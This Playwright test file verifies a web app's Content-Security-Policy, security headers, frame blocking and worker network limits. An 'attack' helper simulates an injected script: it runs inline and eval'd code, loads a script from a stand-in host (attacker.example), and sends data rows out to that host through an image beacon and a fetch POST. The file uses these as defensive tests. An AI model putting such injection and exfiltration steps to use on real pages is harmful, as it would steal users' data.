import { readFileSync } from "node:fs";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import type { Page } from "@playwright/test";
import { expect, test } from "./test";
import { PRELOADED, skipPreload, waitForBundled } from "./bundled";
import { SCREENS } from "./routes";

// The security headers (lib/security-headers.ts) and the per-page list of allowed scripts (scripts/lock-scripts.mjs),
// in a real browser on a production build. `next dev` is looser and proves nothing about either.
const PAGES = ["/", "/accuracy", ...SCREENS.map(({ href }) => href)];
const OUTSIDE = "https://attacker.example";

/** Every complaint the browser makes about the policy, across navigations. */
function watchPolicy(page: Page) {
  const complaints: string[] = [];
  page.on("console", (message) => {
    // Firefox writes it with hyphens.
    if (/content[ -]security[ -]policy/i.test(message.text())) complaints.push(message.text());
  });
  return complaints;
}

for (const path of [...PAGES, "/no-such-page"]) {
  test(`${path} is locked to its own scripts and runs under the policy`, async ({ page }) => {
    test.setTimeout(90_000);
    const complaints = watchPolicy(page);
    const response = await page.goto(path, { waitUntil: "networkidle" });
    const headers = response?.headers() ?? {};
    const policy = headers["content-security-policy"];
    for (const rule of ["connect-src 'self'", "img-src 'self' data:", "form-action 'self'", "object-src 'none'", "base-uri 'none'", "frame-ancestors 'none'"]) {
      expect(policy).toContain(rule);
    }
    expect(policy).not.toContain("'unsafe-eval'");
    expect(headers).toMatchObject({
      "x-content-type-options": "nosniff",
      "x-frame-options": "DENY",
      "referrer-policy": "same-origin",
    });
    expect(headers["permissions-policy"]).toContain("camera=()");
    expect(headers["x-powered-by"]).toBeUndefined();

    const lock = await page.locator('meta[http-equiv="Content-Security-Policy"]').getAttribute("content");
    expect(lock).toMatch(/^script-src 'self' 'wasm-unsafe-eval'( 'sha256-[\w+/]{43}=')+$/);

    if (PRELOADED.has(path)) await waitForBundled(page);
    expect(complaints).toEqual([]);
  });
}

test("the whole path works under the policy, and talks to no other site", async ({ page }) => {
  test.setTimeout(120_000);
  await skipPreload(page);
  const complaints = watchPolicy(page);
  const elsewhere: string[] = [];
  page.on("request", (request) => {
    const url = new URL(request.url());
    if (/^(https?|wss?):$/.test(url.protocol) && url.host !== "localhost:3100") elsewhere.push(request.url());
  });
  await page.route("**/api/ask", (route) =>
    route.fulfill({
      json: {
        ok: true,
        reply: {
          understanding: "Count the rows for each date",
          plan: ["Group by date", "Count"],
          sql: 'SELECT CAST("price_dt" AS DATE) AS day, count(*) AS n FROM "dirty_prices" WHERE "price_dt" LIKE \'2023-%\' GROUP BY 1 ORDER BY 1',
          tables: ["dirty_prices"],
          chart: { mark: "line", x: "day", y: "n", rationale: "rows over time" },
          unanswerable: null,
          clarify: null,
        },
        model: "scripted-model",
        tokens: 50,
        ms: 5,
        promptVersion: "plan-v3",
        remaining: 19,
      },
    }),
  );

  await page.goto("/dataset", { waitUntil: "networkidle" });
  await page.getByLabel("Choose a data file").first().setInputFiles({
    name: "dirty-prices.csv",
    mimeType: "text/csv",
    buffer: readFileSync("test/fixtures/dirty-prices.csv"),
  });
  await expect(page.getByRole("heading", { name: "dirty-prices.csv", exact: true })).toBeVisible({ timeout: 45_000 });

  // The line chart is Vega's, which would compile code if it were let.
  await page.getByRole("link", { name: "Analyst", exact: true }).click();
  await page.getByLabel("Ask the data a question.").fill("Rows over time?");
  await page.getByRole("button", { name: "Ask", exact: true }).click();
  const card = page.getByRole("article", { name: "Rows over time?" });
  await expect(card.locator("svg[role='img'] path").first()).toBeAttached({ timeout: 30_000 });
  await expect(card.locator("svg[role='img'] text").first()).toBeAttached();
  const [markdown] = await Promise.all([
    page.waitForEvent("download"),
    card.getByRole("button", { name: "Save as Markdown", exact: true }).click(),
  ]);
  expect(readFileSync(await markdown.path(), "utf8")).toContain("Rows over time?");

  await page.getByRole("link", { name: "Pivot Tables", exact: true }).click();
  const [csv] = await Promise.all([page.waitForEvent("download"), page.getByRole("button", { name: "Export CSV", exact: true }).click()]);
  expect(csv.suggestedFilename()).toBe("dirty_prices-pivot.csv");
  await page.getByRole("link", { name: "Dashboard", exact: true }).click();
  await expect(page.getByText("Built from your data").first()).toBeVisible({ timeout: 30_000 });

  expect(complaints).toEqual([]);
  expect(elsewhere).toEqual([]);
});

/** What a script that got into the page would try: to run, and to carry rows away. Each entry is true if it worked. */
async function attack(page: Page) {
  // The outside site answers everything, so only the policy can stop a request.
  await page.route(`${OUTSIDE}/**`, (route) => {
    const kind = route.request().resourceType();
    return route.fulfill({
      headers: { "Access-Control-Allow-Origin": "*" },
      ...(kind === "script"
        ? { contentType: "text/javascript", body: "window.outsideScript = true" }
        : kind === "image"
          ? { contentType: "image/svg+xml", body: '<svg xmlns="http://www.w3.org/2000/svg" width="1" height="1"/>' }
          : { contentType: "text/html", body: "ok" }),
    });
  });
  return page.evaluate(async (outside) => {
    const seen = window as unknown as Record<string, unknown>;
    const loaded = (element: HTMLElement) =>
      new Promise<boolean>((resolve) => {
        element.onload = () => resolve(true);
        element.onerror = () => resolve(false);
        document.body.append(element);
      });

    const inline = document.createElement("script");
    inline.textContent = "window.inlineScript = true";
    document.body.append(inline);

    const markup = document.createElement("div");
    markup.innerHTML = `<button onclick="window.handler = true"></button>`;
    document.body.append(markup);
    markup.querySelector("button")?.click();

    // A string handed to setTimeout is eval by another name.
    setTimeout("window.evaluated = true", 0);

    const outsideScript = await loaded(Object.assign(document.createElement("script"), { src: `${outside}/x.js` }));
    const beacon = await loaded(Object.assign(document.createElement("img"), { src: `${outside}/?rows=Manila` }));
    const request = await fetch(`${outside}/`, { method: "POST", body: "Manila" }).then(() => true, () => false);
    await new Promise((resolve) => setTimeout(resolve, 100));
    return {
      inlineScript: seen.inlineScript === true,
      handler: seen.handler === true,
      evaluated: seen.evaluated === true,
      outsideScript: outsideScript && seen.outsideScript === true,
      beacon,
      request,
    };
  }, OUTSIDE);
}

const every = (worked: boolean) => ({
  inlineScript: worked,
  handler: worked,
  evaluated: worked,
  outsideScript: worked,
  beacon: worked,
  request: worked,
});

test("a script that got into the page can neither run nor send rows away", async ({ page }) => {
  const complaints = watchPolicy(page);
  await page.goto("/accuracy", { waitUntil: "networkidle" });
  expect(await attack(page)).toEqual(every(false));
  // The browser says why, which also proves the empty lists above would not have missed anything.
  for (const directive of ["script-src", "img-src", "connect-src"]) {
    expect(complaints.some((complaint) => complaint.includes(directive))).toBe(true);
  }
});

test("the same attacks all work once the policy is taken off, so the test above means something", async ({ page }) => {
  await page.route("**/accuracy", async (route) => {
    const response = await route.fetch();
    const headers = response.headers();
    delete headers["content-security-policy"];
    const body = (await response.text()).replace(/<meta http-equiv="Content-Security-Policy"[^>]*>/, "");
    await route.fulfill({ response, headers, body });
  });
  await page.goto("/accuracy", { waitUntil: "networkidle" });
  expect(await attack(page)).toEqual(every(true));
});

test("no other site can frame a page", async ({ page, browserName }) => {
  // A real second site on this machine. From a made-up public address, Chrome's own rule about reaching local
  // networks blocks the frame first, and this test would pass with no headers at all.
  const other = createServer((request, response) => {
    response.setHeader("Content-Type", "text/html");
    response.end(request.url === "/framed" ? "<h1>Framed</h1>" : `<iframe src="${new URL(request.url ?? "", "http://x").searchParams.get("frame")}"></iframe>`);
  });
  await new Promise<void>((resolve) => other.listen(0, "127.0.0.1", resolve));
  const { port } = other.address() as AddressInfo;
  const show = (frame: string) => page.goto(`http://127.0.0.1:${port}/?frame=${encodeURIComponent(frame)}`);
  try {
    // That site can frame a page across origins when nothing forbids it.
    await show(`http://localhost:${port}/framed`);
    await expect(page.frameLocator("iframe").getByRole("heading", { name: "Framed" })).toBeVisible();

    const [refused] = await Promise.all([page.waitForEvent("requestfailed"), show("http://localhost:3100/accuracy")]);
    expect(refused.url()).toBe("http://localhost:3100/accuracy");
    // Only Chromium says why. Firefox puts a page of its own in the frame, which a test cannot look inside.
    if (browserName === "chromium") expect(refused.failure()?.errorText).toBe("net::ERR_BLOCKED_BY_RESPONSE");
    if (browserName === "firefox") expect(page.frames().map((frame) => frame.url())).not.toContain("http://localhost:3100/accuracy");
    else await expect(page.frameLocator("iframe").locator("#main")).toHaveCount(0);
  } finally {
    other.closeAllConnections();
    other.close();
  }
});

test("the engine's worker reaches this site only, and cannot compile text", async ({ page }) => {
  test.setTimeout(90_000);
  await page.goto("/sql", { waitUntil: "networkidle" });
  await waitForBundled(page);
  const [worker] = page.workers();
  expect(worker.url()).toContain("/duckdb/");
  const reach = (url: string) => worker.evaluate((to) => fetch(to, { mode: "no-cors" }).then(() => "reached", () => "refused"), url);
  await page.route(`${OUTSIDE}/**`, (route) => route.fulfill({ body: "ok" }));
  expect(await reach("http://localhost:3100/results.json")).toBe("reached");
  expect(await reach(`${OUTSIDE}/?rows=Manila`)).toBe("refused");
  const compiled = await worker.evaluate(async () => {
    setTimeout("self.evaluated = true", 0);
    await new Promise((resolve) => setTimeout(resolve, 100));
    return (self as unknown as Record<string, unknown>).evaluated === true;
  });
  expect(compiled).toBe(false);
});
